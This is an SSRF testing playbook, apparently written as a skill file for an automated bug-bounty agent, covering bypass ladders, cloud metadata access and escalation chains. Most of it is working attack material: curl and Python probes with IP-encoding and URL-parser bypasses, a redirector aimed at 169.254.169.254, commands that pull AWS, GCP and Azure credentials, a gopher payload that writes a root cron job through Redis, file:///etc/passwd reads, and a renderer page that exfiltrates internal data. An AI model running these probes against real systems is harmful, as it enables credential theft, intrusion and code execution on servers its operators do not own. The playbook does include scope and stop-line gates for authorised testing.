---
name: ssrf
category: vulnerabilities
description: SSRF testing that turns a server-side fetch into a network-position finding, with the mechanism table, exact curl and python3 probes for direct, blind, token-dispensing and renderer sinks, the address-encoding and parser-differential ladders, the cloud metadata walk delegated to cloud-credential-path, the decision tree, validation, false positives, evidence bar and platform execution path.
depends_on: []
aliases: ["server fetched my url", "internal service banner"]
---

# SSRF

Server-Side Request Forgery lets the server reach networks and services the attacker cannot. A single
user-influenced fetch is a position inside the target's trust zone: the value is not the request but
where it lands. Focus on cloud metadata endpoints, service meshes, Kubernetes, and protocol abuse,
which turn one fetch into credentials, lateral movement, and sometimes code execution.

This file owns the primitive end to end: surface discovery, the oracle, addressing and parser bypasses,
the byte-level probes, the decision tree, and the evidence gate. The credential half of a cloud chain -
which metadata path exists today, how a read becomes a token, how far the role walks - is
`cloud-credential-path`; hand off with the sink's shape.

## Mechanism table

| Mechanism | The assumption that breaks | What you observe | First test |
|---|---|---|---|
| Direct-response fetch | Fetched bodies never reach the user | Internal body in the response | Test 1 |
| Blind fetch | No feature can observe egress | Callback, timing shift, or error class | Test 1, Test 7 |
| Token-dispensing fetch | The call carries only the caller's identity | Collaborator receives a service bearer token | Test 1 |
| Response-shape filter | A valid PDF or image requirement is a control | Fetch happens; only rendering is rejected | Test 3, Test 8 |
| URL resolution | The host is fixed by a trusted base URL | Scheme-relative path overrides the authority | Test 3 |
| Header-gated metadata | A header blocks a sink that cannot set it | An intermediary preserves or injects it | Test 5 |
| Protocol translation | The fetcher only speaks HTTP | gopher, dict, or file reaches a non-HTTP port | Test 6 |
| Artifact rendering | Fetched content stays out of reach | Rendered PDF, video, or screenshot shows it | Test 8 |
| Trust-zone hop | The API filter protects the backend | A worker elsewhere fetches unfiltered | Test 3 |

## Attack surface

**Scope:** outbound HTTP/HTTPS fetchers (proxies, previewers, importers, webhook testers); non-HTTP URL
handlers (gopher, dict, file, ftp, smb); service-to-service hops through gateways and sidecars; cloud
metadata endpoints, instance services, and control planes.

**Direct URL params:** `url`, `link`, `fetch`, `src`, `webhook`, `avatar`, `image`, `callback`,
`redirect`, `proxy`, `source`, `uri`, `host`, `dest`, `target`, `feed`, `rss`, `api_url`, `endpoint`,
`load`, `page`, `file`, `path`, `data`, `resource`.

**Header-based params:** `Host`, `X-Forwarded-Host`, `X-Forwarded-For`, `X-Original-URL`,
`X-Rewrite-URL`, `X-Real-IP`, `Forwarded`, `True-Client-IP`, `Referer`, `Origin`, `X-Forwarded-Server`.

**Indirect sources:** Open Graph and link previews, PDF/image renderers, analytics Referer trackers;
import/export jobs, webhook and callback verifiers, RSS/Atom fetchers; cookie values holding JSON with
URL-like fields interpolated into backend API paths.

**Protocol-translating services:** PDF via wkhtmltopdf or headless Chrome, image pipelines, document
parsers; SSO validators, archive expanders, screenshot and PDF generation endpoints.

**Less obvious:** GraphQL resolvers that fetch by URL, background crawlers; repository and package
managers (git, npm, pip), calendar (ICS) fetchers; CI/CD pipeline configs that fetch remote resources.

## Discovery signals

Technology fingerprints that indicate high SSRF probability:

| Signal | Where to find | Why vulnerable |
|---|---|---|
| WordPress `/xmlrpc.php` | Path scan | `pingback.ping` is unauthenticated blind SSRF on every install |
| Sentry (`/api/0/`, `sentrysid` cookie) | Headers, paths | Source scraping fetches arbitrary URLs |
| PlantUML renderer | Path scan, docs | `!include http://` is SSRF by design |
| Cloudflare Image Resizing `/cdn-cgi/image/` | URL paths | Missing origin restriction gives an open proxy |
| Image proxy (`/icon`, `/favicon`, `/image-proxy`) | Path scan | Fetches images for any domain |
| Celery Flower (`/flower/`, `/api/tasks`) | Path scan, ports | Exposed admin UI with task execution |
| Spring Actuator (`/actuator/env`, `/actuator/jolokia`) | Path scan | Env secrets and JMX RCE |
| Grafana (`/api/datasources/proxy/{id}`) | Path scan | Datasource proxy is a designed SSRF primitive |
| Angular Universal with `useAbsoluteUrl` | Framework fingerprint | SSR builds outbound URLs from Host |
| Next.js `_next/image` on Netlify | Framework plus CDN | `@netlify/ipx` performs a server-side fetch |
| Headless screenshot/PDF endpoint | Feature scan | Renders attacker HTML in the server's network |
| Kafka Connect (`/connectors`) | Port scan | `HttpSinkConnector` URL reaches internal services |
| AsciiDoctor rendering | Feature scan | `counter` re-enables `kroki-fetch-diagram`: SSRF plus file write |

## Safety gate before the first probe

SSRF probes are read-only; the chains are not. Redis `CONFIG SET`, Docker creation, FastCGI writes, and
cloud API calls change state or spend an identity.

1. Confirm hosts and ports are in `program_intel` scope and the class is payable.
2. Pick the least important surface that carries the fetch: a preview or image endpoint beats checkout
   and the main page.
3. Decide the stop line first: one callback, one metadata root listing, one internal read with no user
   data. Record it with `record_fact` before testing.
4. If the only sink is state-changing and no isolated instance exists, record blocked instead of firing
   it at production.

## Probe harness

Every test below uses these primitives. `req()` keeps the client honest: no redirect following, an
explicit timeout, and a marker per attempt.

```python
import json, time, urllib.error, urllib.parse, urllib.request

TARGET = "https://target.example"
CB_URL = "https://oob.example/oob/<32-hex-token>"   # oob_create url; never invent it
MARK = "obs-9f3a"

class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **kw):
        return None

OPENER = urllib.request.build_opener(NoRedirect)

def req(url_or_req, timeout=15):
    """Fetch and return (status, headers, body, seconds). Never raises, never redirects."""
    t0 = time.perf_counter()
    try:
        with OPENER.open(url_or_req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read(4000), time.perf_counter() - t0
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(4000), time.perf_counter() - t0
    except Exception as e:
        return 0, {}, str(e).encode(), time.perf_counter() - t0

def sink(path, method="GET", body=None, headers=None):
    """Call the target feature that performs the fetch, with our URL as input."""
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    h.update(headers or {})
    return req(urllib.request.Request(TARGET + path, data=data, headers=h, method=method))
```

## Test 1: Primitive and oracle

Three questions, in order: does a server-side request leave the process, does the response change, and
does the fetch carry the server's identity. Mint the oracle with `oob_create`, put its URL in the
payload, then poll `oob_hits` with the token and `after_id`.

```bash
# Platform: mint the oracle first, then paste the returned url and token here.
# oob_create purpose="blind SSRF in the image importer" ttl_minutes=30
CB="https://oob.example/oob/0123456789abcdef0123456789abcdef"
T="https://target.example"

# 1. Baseline: the feature with a benign, public URL.
curl -sS -o /dev/null -w 'base status=%{http_code} time=%{time_total}\n' \
  -X POST "$T/api/import" -H 'Content-Type: application/json' \
  -d '{"url":"https://example.com/"}'

# 2. Callback: the same call pointed at the collaborator.
curl -sS -o /dev/null -w 'cb status=%{http_code} time=%{time_total}\n' \
  -X POST "$T/api/import" -H 'Content-Type: application/json' \
  -d "{\"url\":\"$CB/probe1\"}"

# 3. Platform: oob_hits token=<token> after_id=<highest id> wait_seconds=60.
# A hit with the target's remote_addr and user-agent proves egress.
```

```python
# Same two calls without curl, for a sink that needs a cookie or a token.
st, hd, body, secs = sink("/api/import", "POST", {"url": CB_URL + "/probe2"})
print("submit", st, "in", round(secs, 3), "s", "body_len", len(body))
# Token-dispensing sink: compare the Authorization header the target sent with your
# own session's token; a different bearer means the fetch re-used a service identity.
```

Reading it:

- Callback with a target-side `remote_addr`: egress confirmed.
- `200` with no callback and an empty body: the fetch may still have happened. Compare status and length
  against the baseline.
- A callback carrying a bearer or API key: a credential oracle. Stop firing and record the header.
- Baseline and callback both `400` with the same body: the parameter is not the parameter. Run the
  variant matrix before dismissing the endpoint.

## Test 2: Internal addressing and the encoding ladder

Every variant is the same request with one encoding changed. The point is not to spray: it is to find
which parser the defense uses, because the bypass follows it.

```bash
T="https://target.example"; CB="https://oob.example/oob/<token>"
for h in 127.0.0.1 2130706433 0177.0.0.1 0x7f000001 127.1 '[::1]' \
         '[::ffff:127.0.0.1]' '127%2e0%2e0%2e1' '0:0:0:0:0:ffff:127.0.0.1'; do
  printf '%-38s ' "$h"
  curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' --max-time 12 \
    --get "$T/fetch" --data-urlencode "url=http://$h/<token>/probe3"
done
```

| Encoding | Value for 127.0.0.1 | Bypass mechanism |
|---|---|---|
| Decimal | `2130706433` | `filter_var` rejects it, the guard skips, the stack resolves it |
| Octal | `0177.0.0.1` | Same guard-skip as decimal |
| Hex | `0x7f000001` or `0x7f.0.0.1` | Same guard-skip |
| Compressed | `127.1` or `127.0.1` | Fewer octets bypasses a four-group regex |
| IPv6 mapped | `[::ffff:127.0.0.1]` or `[::ffff:7f00:1]` | Bypasses IPv4-only filters |
| Encoded dots | `127%2e0%2e0%2e1` | Bypasses string-match filters |
| Mixed notation | `0:0:0:0:0:ffff:127.0.0.1` | Long-form IPv6 bypasses pattern matchers |

**PHP-specific:** `filter_var(FILTER_VALIDATE_IP)` has a stricter view of "valid IP" than the network
stack. If the guard returns early when `filter_var` returns false, ANY non-standard IP format bypasses
the whole protection. That is a guard design bug, not a parser bug, and the report must say which one it
is. Also vary the resolving name: `localhost`, a domain whose A record is loopback, `127.0.0.1.nip.io`,
a hostname you control with a low TTL. A string blocklist on `localhost` is not a control.

## Test 3: URL parser and resolution differentials

Test the validator and the fetcher separately: the point is two parses of one string. A `400` with a
filter message means the validator rejected; a `404` or `200` means the fetcher ran.

```bash
T="https://target.example"; A="allowed.example"; E="oob.example"
while IFS= read -r u; do
  printf '%-46s ' "$u"
  curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' --max-time 12 \
    --get "$T/fetch" --data-urlencode "url=$u"
done <<'EOF'
http://allowed.example@oob.example/p
http://oob.example/p#@allowed.example
http://oob.example/allowed.example/p
http://oob.example./p
http://oob.example:80/p
http://oob.example\@allowed.example/p
//oob.example/p
http://%6fob.example/p
http://oob.example/%2e%2e/allowed.example
EOF
```

| Pattern | Example | How it works |
|---|---|---|
| `@`-userinfo | `http://allowed@evil.com` | Validator sees `allowed`; client uses `evil.com` |
| Fragment truncation | `http://evil.com/path#@allowed` | Fragment drops the suffix |
| Dual `Content-Type` | `image/png` then `text/html` | Proxy checks the first, browser renders the second |
| `X-Forwarded-Host` override | `X-Forwarded-Host: allowed@target:port` | Backend honors it over Host |
| Full URI request line | `GET http://evil.com/ HTTP/1.1`, `Host: target` | Edge routes by Host, origin reads the URI path |
| Unanchored regex | `http://evil.com/allowed.co/path` | `allowed\.co` matches a path segment |
| Trailing dot | `internal.` versus `internal` | DNS treats them alike, string comparison does not |
| Default port | `http://evil.com:80` versus `http://evil.com` | Port normalization differs |
| Ideographic full stop | U+3002 instead of `.` | Some parsers normalize it to a dot |
| Schemeless URL | `//evil.com/path` | Validator may require a scheme; fetcher prepends one |
| Percent-encoded host | `%65vil.com` to `evil.com` | Validator sees encoded, fetcher decodes |
| Backslash separator | `http://evil.com\@allowed` | Some parsers treat `\` as a path separator |

The scheme-relative form is the one scanners miss: a library joining a trusted base URL with an attacker
path replaces the authority when the path starts with `//`. Trace where input reaches the client path,
then send `//collaborator/` and its encoded spellings.

## Test 4: Redirects and DNS rebinding

Two time-of-check delays: the allowlist runs on the first URL and the fetch follows the second, or the
allowlist resolves the name and the fetch resolves it again later.

```python
# Attacker redirector: an allowlisted host answers 302 to the internal target.
from http.server import BaseHTTPRequestHandler, HTTPServer

class Redirector(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", "http://169.254.169.254/latest/meta-data/")
        self.end_headers()
    def log_message(self, *a):
        pass

HTTPServer(("0.0.0.0", 8000), Redirector).serve_forever()
# Submit http://<your-host>:8000/ to the sink and see whether the second hop leaves.
```

```bash
# DNS rebinding with no infrastructure: rbndr.us alternates two hex IPv4 values per query.
curl -sS -o /dev/null -w 'rbndr status=%{http_code}\n' --max-time 12 \
  --get "$T/fetch" --data-urlencode 'url=http://7f000001.c0a80001.rbndr.us/'
# nip.io and sslip.io answer stably and only test the string filter, not the race.
curl -sS -o /dev/null -w 'nip status=%{http_code}\n' --max-time 12 \
  --get "$T/fetch" --data-urlencode 'url=http://127.0.0.1.nip.io/'
```

| Variant | Technique | Infrastructure |
|---|---|---|
| rbndr.us | `7f000001.c0a80001.rbndr.us` alternates per query | None |
| CNAME chain evasion | Unique labels prevent resolver caching | Authoritative DNS |
| Resolution failure fall-through | DNS fails in validation, guard skips, client re-resolves | Intermittent DNS |
| Dual-IP authoritative | Different A records by query counter | Authoritative DNS |
| nip.io, sslip.io | `127.0.0.1.nip.io` resolves to 127.0.0.1 | None |

Go's `http.Client` follows up to 10 redirects without re-validating; Ruby `Kernel.Open` follows redirects
without re-checking the allowlist; custom clients switch protocol on redirect (http to file or gopher). A
whitelisted third-party domain answering 302 is enough, so DNS control is not needed.

## Test 5: Cloud metadata and the header gate

The primitive question is narrow: can the sink send the provider's required header, or is an
intermediary that will. The provider walk, token flow, and role read belong to `cloud-credential-path`;
here only reachability and the sink's shape. Run these from the workload when you have a shell, or
through the sink when it allows headers, method, and a path. Record which one you used.

```bash
# AWS IMDSv1: plain GET, no header.
curl -sS 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'

# AWS IMDSv2: PUT to mint the token, then GET with it.
TOKEN=$(curl -sS -X PUT 'http://169.254.169.254/latest/api/token' \
  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'

# ECS/EKS: GET http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI

# GCP: the Metadata-Flavor header is the gate; omitting it is the control.
curl -sS -H 'Metadata-Flavor: Google' \
  'http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true&alt=json'
curl -sS 'http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true&alt=json'

# Azure: Metadata header plus api-version; resource is mandatory.
curl -sS -H 'Metadata: true' \
  'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
curl -sS -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
```

GCP detail that still matters: a header-free request is blocked, so a sink that cannot set headers
cannot read metadata directly. The pre-2020 legacy metadata versions are shut down and are not a probe
target. What remains is header handling through the path: a doubled segment such as
`/computeMetadata//v1/`, semicolon truncation, an HTTP/1.0 request, or an intermediary that preserves
the header you set. Re-verify each live instead of assuming one family works. `?recursive=true&alt=json`
dumps all instance attributes, including `kube-env`, in one request; `?alt=json` forces JSON through
renderers that only display JSON.

```http
GET /computeMetadata//v1/instance/attributes/?recursive=true&alt=json HTTP/1.0
Host: metadata.google.internal
Metadata-Flavor: Google

```

HTTP/1.0 drops keep-alive semantics, the doubled segment probes normalizers, and the header sits on its
own line. Which hop rewrites which byte is the differential to measure.

If the sink can set arbitrary headers or methods, IMDSv2, the GCP header path, and Azure all open; if it
reflects or allows CRLF injection into the request line or a header, the same gate falls without an
intermediary, so header reflection deserves one dedicated probe.

## Metadata and internal targets by provider

The AWS, GCP and Azure paths sit in the Test 5 commands; the rest of the provider map:

| Provider | Target | Gate |
|---|---|---|
| AWS ECS/EKS | `169.254.170.2` plus `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | environment path, no header |
| Alibaba | `100.100.100.200/latest/meta-data/` | a different IP from the standard one |
| Oracle | `192.0.0.192/latest/` | provider-specific IP |
| DigitalOcean, Hetzner | `169.254.169.254/metadata/v1/` | no header |
| Kubelet | 10250 authenticated, 10255 deprecated read-only; `/pods`, `/metrics`, exec/attach | service-account token or anonymous 10255 |
| Kubernetes API | `https://kubernetes.default.svc/` | cluster DNS name plus in-cluster token |
| Internal services | Docker `2375/v1.24/containers/json`; Redis/Memcached via `dict://` or gopher; Elasticsearch `9200/_cat/indices`; RabbitMQ, Kafka REST, Celery/Flower, Jenkins; FastCGI `gopher://localhost:9000/`; Prometheus `9090/api/v1/targets` | default installs with no auth |

## Test 6: Protocol translation and write primitives

Gopher speaks raw text protocols: Redis, SMTP, IMAP, HTTP, and FastCGI. The URL is a percent-encoded
blob, so build it in code and never by hand.

```python
import urllib.parse

def gopher(host, port, payload):
    """A gopher URL carrying raw bytes; _ marks the gopher selector."""
    return f"gopher://{host}:{port}/_" + urllib.parse.quote(payload, safe="")

redis_cron = (
    b"CONFIG SET dir /var/spool/cron\r\n"
    b"CONFIG SET dbfilename root\r\n"
    b"SET x \"\\n*/1 * * * * root id > /tmp/obs_proof\\n\"\r\n"
    b"SAVE\r\n"
)
smtp_probe = b"HELO obs\r\nMAIL FROM:<a@obs.example>\r\nRCPT TO:<root@localhost>\r\nQUIT\r\n"
print(gopher("127.0.0.1", 6379, redis_cron))
print(gopher("127.0.0.1", 25, smtp_probe))
```

File and wrapper schemes worth submitting verbatim: `file:///etc/passwd`,
`file:///proc/self/environ`, and the language-specific `php://`, `expect://`, `jar:`, `netdoc:`,
`smb://`. On Windows, a UNC path in a `file://` URL or path parameter reaches internal SMB/WebDAV.

Write primitives in ascending risk: Redis `SET`/`CONFIG SET` for cron or authorized_keys, Docker
container creation, FastCGI record craft for file write, admin MBean load through Jolokia. Each changes
the target: do not fire one until the read-only chain proved reachability.

## Test 7: Blind port map and timing oracle

When nothing is reflected and the collaborator says only that something resolved, timing is the
channel. Measure the minimum of several samples per port, never one, and hold the request shape fixed.

```python
import statistics
from urllib.parse import urlencode

PORTS = [22, 80, 443, 2375, 3306, 5432, 6379, 8080, 8443, 9200, 10250]

def timed(port, samples=3):
    ts = []
    for _ in range(samples):
        u = TARGET + "/fetch?" + urlencode({"url": f"http://127.0.0.1:{port}/"})
        st, hd, body, secs = req(u, timeout=8)     # harness helper, no redirects
        ts.append(secs)
    return min(ts), statistics.median(ts)

for p in PORTS:
    lo, med = timed(p)
    print(f"port {p:5d} min={lo:.3f}s med={med:.3f}s")
```

Reading it:

- Open port fast, closed port timing out: `min` is the discriminator; one sample is noise.
- A port that answers in band is Test 1 again with stronger proof.
- Uniform errors across every address and protocol: egress is blocked. Record the negative, not a
  "maybe".
- A delay on one address that disappears on a control address is the differential. Double the payload
  and require the delay to scale before calling it a timing oracle.
- Error text works in band too: tabulate strings against network states and reuse the table as a
  scanner; short timeouts make the classes cleaner.

## Test 8: Artifact channels for renderer sinks

When the sink is a PDF, screenshot, or video pipeline, the fetch happens in the renderer's network
context and the output artifact is the exfiltration channel. An upload that returns `200` for any valid
file is not a negative; a scanner reading only status never sees this class.

```bash
cat > /tmp/obs_render.html <<'EOF'
<html><body>
<iframe src="http://169.254.169.254/latest/meta-data/" width="900" height="600"></iframe>
<iframe src="http://127.0.0.1:9090/api/v1/targets" width="900" height="600"></iframe>
</body></html>
EOF

curl -sS -o /tmp/obs_render.out -D /tmp/obs_render.hdr \
  -w 'render status=%{http_code} type=%{content_type} len=%{size_download}\n' \
  -X POST "$T/api/render" -H 'Content-Type: text/html' \
  --data-binary @/tmp/obs_render.html

file /tmp/obs_render.out
grep -a -c 'OBS-MARK' /tmp/obs_render.out       # marker you planted on a controllable page
```

For media pipelines, an HLS playlist inside a video container makes the transcoder fetch arbitrary URIs
and the artifact displays the content. Use a marker page you control so the artifact is self-proving,
then hand the credential-bearing target to `cloud-credential-path`.

## Internal surface enumeration after confirmation

After the callback proves egress, execute these in order. Do not stop at "I can reach internal hosts".

1. **Discover internal hostnames**: query metadata service-discovery endpoints, read `/etc/hosts` and
   `/proc/self/environ` through a file wrapper, and probe DNS for `*.internal`, `*.local`, and
   `*.svc.cluster.local`.
2. **Port-sweep each host**: timing differentials on 80, 443, 8080, 8443, 6379, 9200, 5432, 3306, 27017,
   2375, 10250, 9090, using the Test 7 method with a control address.
3. **Sweep well-known paths** on each open port: `/admin`, `/debug`, `/metrics`, `/healthz`, `/api`,
   `/console`, `/v1/`, `/internal/`, `/_cat/indices`, `/pods`.
4. **Pivot on the authenticated context**: use metadata credentials or leaked service-to-service tokens to
   authenticate against discovered internal APIs.
5. **Extract the prize**: secrets, database rows, environment variables, or configuration that proves
   durable impact, not merely reachability. Write-side primitives (Redis `SET`/`CONFIG SET`, container
   creation, FastCGI write) only when read alone cannot prove impact, and only after recording intent.

## Decision tree

Walk top to bottom and stop at the first branch that answers.

1. **Is there a user-influenced URL or host anywhere in the request?** Body, query, path, header,
   cookie, nested JSON. If no, the class is not here.
2. **Does a server-side request occur?** A collaborator hit, a reflected internal body, or a
   response-shape change confirms it. If unproven, stay in Test 1 and do not skip to metadata.
3. **What does the sink expose?** Body: direct fetch. Status or length only: blind, Test 7. Artifact
   only: renderer, Test 8. Identity in the outbound request: token oracle, Test 1.
4. **What is the defense?** Fingerprint it from the status class (`400` before fetch, `404`/`500` after),
   then take the matching Defense-bypass row.
5. **Can the sink set headers or methods?** Yes: Test 5 directly. No: look for a redirect hop, a
   header-preserving intermediary, or a scheme-relative URL, then re-test.
6. **Which target is worth the read?** Metadata first on a cloud workload, then Kubernetes, then the
   internal service list.
7. **Is the fetched content observable?** In band, quote it. Out of band, artifact, timing, or error
   class, with the channel in the evidence. No channel means a lead, not a finding.
8. **Can the chain go one hop safely?** One bounded read with the credential, no user data, no writes,
   then stop and report; the walk is `cloud-credential-path`.

The order is fixed: oracle, addressing, parser bypasses, redirects, protocols, metadata. Starting at
metadata is guessing with a credential.

## Validation

1. Prove a server-initiated request: a collaborator interaction with the target's address, or an
   internal-only response the client could not have fabricated.
2. Show access to a non-public resource: metadata, an internal admin panel, or a service port not
   exposed to the internet. Name the address and port.
3. Prefer a minimal-impact credential access (a short-lived token) or a harmless internal read over
   anything that changes state or reads user data.
4. Confirm reproducibility and document the parameter controlling scheme, host, port, headers, method,
   and redirects. A finding that cannot be replayed is a lead.
5. Record a control: the same request with the internal address replaced by a dead address.

## False positives

- Client-side fetches only. The request came from the tester's browser, not the server.
- Strict allowlists with DNS pinning and no redirect following. A blocked redirect is a control working.
- SSRF simulators and mocks returning canned responses without egress. Compare against a real fetch.
- Blocked egress confirmed by uniform errors across every target and protocol. That is a negative.
- Collaborator hits whose source is the tester's machine or the reviewing proxy. Read `remote_addr`.
- A reflected URL in your own response. Reflection is not a fetch; the callback or internal body is.

## Chain to impact

**SSRF to cloud metadata to cluster takeover.** A screenshot SSRF on a headless browser reaches GCP
metadata with the provider header or a header-handling bypass, dumps `kube-env`, extracts a kubelet
client certificate and key, lists pods, reads a service-account token, and execs into a pod as root. A
retail platform's renderer SSRF followed this shape; the credential half is `cloud-credential-path`.

**SSRF to AWS IMDS to cloud account.** A DNS-rebinding or filter bypass reaches
`169.254.169.254/latest/meta-data/iam/security-credentials/`, returns temporary IAM credentials, and
those call the cloud API. The difference between a low and a high report is which API read it unlocks.

**SSRF through Kafka Connect to Jolokia to RCE.** `HttpSinkConnector` URL to an internal Jolokia JMX
endpoint, a malicious MBean loaded, code execution.

**SSRF to internal API to data exfiltration.** Path traversal in a cookie plus a whitelisted redirect
reaches an internal subdomain, downloads an APK, and the extracted token completes an app compromise.

**SSRF to port scan to service discovery to RCE.** A blind timing oracle maps internal ports, finds
Redis, Docker, or Jolokia, and protocol smuggling executes commands.

**SSRF to cross-service token theft.** The fetch attaches the server's service token and a parameter
selects which service, so one user token becomes any service's token.

**Angular Universal Host header to redirect to metadata to IAM.** Framework SSRF from a Host header in
SSR, amplified by a redirect, ends at cloud metadata and cloud account access.

**Anti-pattern:** do not file a report that lists hypothetical impacts. "An attacker could access
internal services" is not a finding; "attacker extracted IAM credentials and read the account list" is.
Execute the chain or downgrade to informational.

## Evidence bar

| Artefact | What it must show | Source |
|---|---|---|
| Outbound proof | Collaborator hit with target-side `remote_addr`, or internal body | `oob_hits`, `traffic_get` |
| Request shape | Parameter, method, headers, encoding that control the fetch | `traffic_blob` |
| Target identity | Address, port, and what answered: header line, title, JSON key | Response bytes |
| Control | Dead-address variant, or header-free metadata request that fails | Paired responses |
| Impact artefact | Credential, internal page, or artifact that proves the read | Metadata JSON |
| Scope and safety | Endpoint in scope, least-important surface, no user data read | `program_intel` |

A finding needs all six. A collaborator hit alone is a lead; the reachable internal target is the
finding, and the credential is the escalation. Store baseline and proof as traffic refs with roles
`baseline` and `proof`; the negative control is `verification`.

## Platform execution path

1. `chain-building` `vulnclass="ssrf"` for the chain skeleton and proof bar; `text` when the name
   does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` for scope and payability; `detail` when
   policy bounds internal probing.
3. `traffic_search` `host` with `contains` (`url`, `fetch`, `import`, `preview`) or `body_contains`
   (`callback`, `metadata`) for the request carrying the parameter; `traffic_get` `id`; `traffic_blob`
   `hash` when truncated. Collaborator exchanges are not stored; put their headers in `record_fact`.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`; `action="register"`
   `max_accounts=2` when the sink needs a login; `action="list"` `reveal=true` only for replay;
   `action="email_check"` with `subject_contains` or `link_regex`; `action="delete"` at the end.
5. `oob_create` with `purpose` and a short `ttl_minutes`; check `configured`; `oob_hits` with `token`,
   `after_id`, `wait_seconds`; quote `remote_addr`, `user_agent`, headers.
6. `insert_assets` one `endpoint` asset with `url`, upper-case `method`, `params`
   `{location,name,value,type}`, and a proven internal service as a `service` asset.
7. `record_fact` once per verdict: `summary` classification, `detail` request shape plus internal
   answer, `evidence` one line, `confidence` `observed`/`inferred`; negatives in `facts[]`.
8. `report_finding` with `vulnclass="ssrf"`, `name` (class plus endpoint, 96 characters), `severity`,
   `summary`, `evidence`, `description` root cause, `impact` identity or data reached, `remediation`,
   `asset_ids`, `intent_id`, `traffic_refs` roles `baseline`/`proof`/`verification`/`supporting`.
9. `bind_finding_traffic` with `finding_id` and verified refs; `get_finding_traffic` then
   `update_finding_report` with the `evidence_version` read; `list_findings` first for duplicates.
10. `browser_session` `open`/`navigate` with `lease_id`, `screenshot`, `har`; `honeypot_check` on a
    strange host; `update_finding_escalation`/`confirm_finding_escalation` when impact rises.

## Persistence and retry discipline

Never mark an endpoint "not vulnerable to SSRF" after one or two denials. A rejected payload means one
shape failed, not that the endpoint is safe. Run the variant matrix.

| Variant class | Examples |
|---|---|
| Parameter name | If `url` fails: `link`, `src`, `target`, `dest`, `redirect`, `next`, `return`, `callback`, `webhook`, `host`, `proxy`, `fetch`, `preview`, `feed`, `image`, `avatar`, `import`, `source`, `uri`, `site` |
| Scheme | `http://`, `https://`, `//`, `\\`, no scheme, `file://`, `gopher://`, `dict://`, `ftp://`, `smb://`, `jar://`, `netdoc://` |
| Address encoding | `127.0.0.1`, `0.0.0.0`, `0x7f.0.0.1`, `0177.0.0.1`, `2130706433`, `127.1`, `[::1]`, `[::ffff:127.0.0.1]`, `localhost`, a rebinding hostname |
| URL parsing | `http://allowed@internal`, fragment drop, query-string hide, `http://allowed/..\@internal`, `http://internal#@allowed`, `%2F`, `%252F` |
| Redirect abuse | A URL you control that 301/302s to the internal target, followed without a second check |
| DNS rebinding | `rbndr.us` with zero infrastructure, or `nip.io` for the string-filter case |

Run 3 classes with 3 payloads each, nine attempts, before dismissing. Also vary the location: query
`?url=`, path `/fetch/http:/...`, nested JSON `{"options":{"src":"..."}}`, a cookie value, a header.

**False negatives that look like denials:** `200` with an empty body (check the callback); `500` (often
the SSRF worked and the upstream crashed); responses over five seconds (internal port probe against a
silent drop); `403` with no detail (WAF or internal target; a callback separates them). And the status
differential: `400` means the filter rejected before the fetch, `404` means it passed and the target
returned nothing, which separates "blocked" from "passed" better than any body text.

## Defense-bypass pairs

| Defense | Bypass | Condition |
|---|---|---|
| String blocklist on `localhost` | A domain that resolves to loopback | Any |
| PHP `filter_var(FILTER_VALIDATE_IP)` guard | Non-standard IP format, so the guard skips | PHP |
| Pin-the-IP resolution | DNS failure fall-through to the hostname | DNS error path |
| GCP `Metadata-Flavor` requirement | Path variant, semicolon, HTTP/1.0, or header preservation | GCP |
| Go `CheckRedirect` policy | Go follows 10 redirects without re-validating | Go |
| Unanchored host allowlist regex | Trusted domain as a path segment | Regex-based |
| AsciiDoctor attribute lock | `counter` macro ignores parse-time locks | AsciiDoctor |
| Domain whitelist on a URL parameter | 302 after the whitelist passes | Redirect following |
| IP blocklist on private ranges | CNAME chain with unique labels prevents caching | Custom DNS |
| CDN origin allowlist | Not configured, so the default is open | CDN default |
| SSRF filter on the public API | A worker in another trust zone lacks the filter | Multi-tier |

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-025` | The event API fetched `payload.urls[].url` with the server's own service token, and `url_type` chose which service's token was attached. Basis of the token oracle and the `403`/`500` differential; `localtest.me` to 127.0.0.1 is the filter bypass. |
| `synack-023` | An AVI carrying an HLS playlist made ffmpeg fetch arbitrary URIs, and the video displayed the content; the upload returns 200 for any valid video, so status is not success. Basis of Test 8. |
| `synack-007` | A server-side HTML-to-PDF renderer executed stored script and reached an internal host, with the PDF as exfiltration channel. Basis of the renderer sink. |
| `synack-005`, `vendor-003` | Response time port-scanned an internal host (21/22/23/443 slower than 80/445/8443), and an open reverse proxy shows up by pointing `Host` at a unique collaborator token. Basis of Test 7 and the Host oracle. |
| `synack-028` | An exposed Squid on 3128 proxied inward as well as outward; `ping -R` recovered internal routing, then admin UIs answered unauthenticated. Internal addressing is recoverable, not only guessed. |
| `synack-047` | A PDF endpoint proxied to an internal service; the valid-PDF requirement was a filter description, and `proxytohost` chose the destination. Basis of response-shape filters and proxy parameters. |
| `vendor-025` | A library joined a trusted base URL with an attacker path and `//evil.com` replaced the authority. Basis of the scheme-relative override and of tracing resolution. |
| `vendor-005` | The 2025 index argues for channel-first design: enumerate every observable before calling a blind bug unexploitable. Basis of the blind evidence bar. |

## Pro tips

1. Prefer OAST callbacks first, then internal addressing and protocols. A callback settles whether the
   server fetched; everything else builds on it.
2. Fingerprint the defense before choosing a payload: the status class and error text name the guard,
   and each guard has one row in the Defense-bypass table.
